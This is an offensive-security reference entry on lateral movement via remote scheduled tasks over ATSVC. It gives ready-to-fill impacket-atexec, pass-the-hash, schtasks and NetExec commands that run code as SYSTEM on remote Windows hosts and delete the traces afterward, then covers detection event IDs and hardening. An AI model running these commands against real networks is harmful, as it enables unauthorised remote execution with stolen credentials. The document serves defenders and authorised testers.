---
id: LM-ATSVC-SCHTASK
title: "Remote Scheduled Tasks via ATSVC (atexec / schtasks)"
category: lateral-movement
attack: ["T1053.005"]
platforms: ["windows", "ad"]
tags: ["scheduled-task", "atsvc", "atexec", "schtasks", "impacket"]
tools: ["impacket", "schtasks", "netexec"]
risk: medium
---
# Remote Scheduled Tasks via ATSVC (atexec / schtasks)

> **ATT&CK:** T1053.005 · **Category:** Lateral Movement · **Platforms:** windows, ad · **OPSEC risk:** medium

## Overview

Remote scheduled-task execution registers a task on a target over the Task Scheduler RPC interfaces (ATSVC / ITaskSchedulerService, reached through \\PIPE\\atsvc over SMB 445) and triggers it to run a command, typically as SYSTEM. Impacket's atexec.py creates a transient task, captures its output, and deletes it; native schtasks.exe /S does the same for interactive use. It is a staple fallback when you hold SMB admin access but want execution without installing a service (quieter than PsExec, LM-PSEXEC-SMB) or when WMI/DCOM are blocked.

## Commands

```bash
# Create a task over ATSVC, run the command as SYSTEM, read the output, then delete the task automatically.
impacket-atexec <DOMAIN>/<USER>:'<PASSWORD>'@<TARGET> "whoami"
# Same flow via Pass-the-Hash.
impacket-atexec -hashes :<HASH> <DOMAIN>/<USER>@<TARGET> "ipconfig /all"
# Native: register a remote one-time task that runs as SYSTEM, then start it on demand.
schtasks /create /S <TARGET> /U <DOMAIN>\<USER> /P <PASSWORD> /TN <TASKNAME> /TR "cmd.exe /c <COMMAND>" /SC ONCE /ST 00:00 /RU SYSTEM /F
schtasks /run /S <TARGET> /U <DOMAIN>\<USER> /P <PASSWORD> /TN <TASKNAME>
# Clean up the task afterward to reduce artifacts.
schtasks /delete /S <TARGET> /U <DOMAIN>\<USER> /P <PASSWORD> /TN <TASKNAME> /F
# One-shot command execution through NetExec's task-scheduler (atexec) method.
netexec smb <TARGET> -u <USER> -H <HASH> --exec-method atexec -x "whoami"
```

## Detection & OPSEC

The Microsoft-Windows-TaskScheduler/Operational log is the key telemetry — Event IDs 106 (task registered), 140 (updated), 141 (deleted), and 200/201 (action started/completed). With 'Audit Other Object Access Events' enabled, the Security log adds 4698 (scheduled task created), 4699 (deleted), and 4702 (updated). SMB named-pipe access to \\PIPE\\atsvc appears as 5145 (detailed file share, RelativeTargetName atsvc) and the auth as 4624 logon type 3. atexec's signature is a rapidly created, randomly named task that runs cmd.exe with output redirected to a file under \\Windows\\Temp, then deleted within seconds — and 4688 showing svchost (Schedule service) or taskhostw/taskeng.exe spawning cmd.exe/powershell.exe. Quieter than PsExec (no 7045), but 4698/106 are reliable when task auditing is on; native schtasks blends more with legitimate admin use.

## Remediation

Enable 'Audit Other Object Access Events' (4698/4699/4702) and forward TaskScheduler/Operational logs centrally; alert on task creation originating from network logons, tasks configured to run as SYSTEM executing cmd/powershell, and create-then-delete within seconds. Restrict remote Task Scheduler / \\PIPE\\atsvc access and block SMB 445 between workstations via host firewall and segmentation. Enforce LAPS and a tiered-admin model so local-admin credentials cannot register tasks fleet-wide. Add EDR rules for taskhostw/taskeng/svchost spawning shells and monitor transient output files in \\Windows\\Temp. Limit who holds admin logon rights via GPO.

## References

- https://attack.mitre.org/techniques/T1053/005/
- https://github.com/fortra/impacket
- https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/schtasks

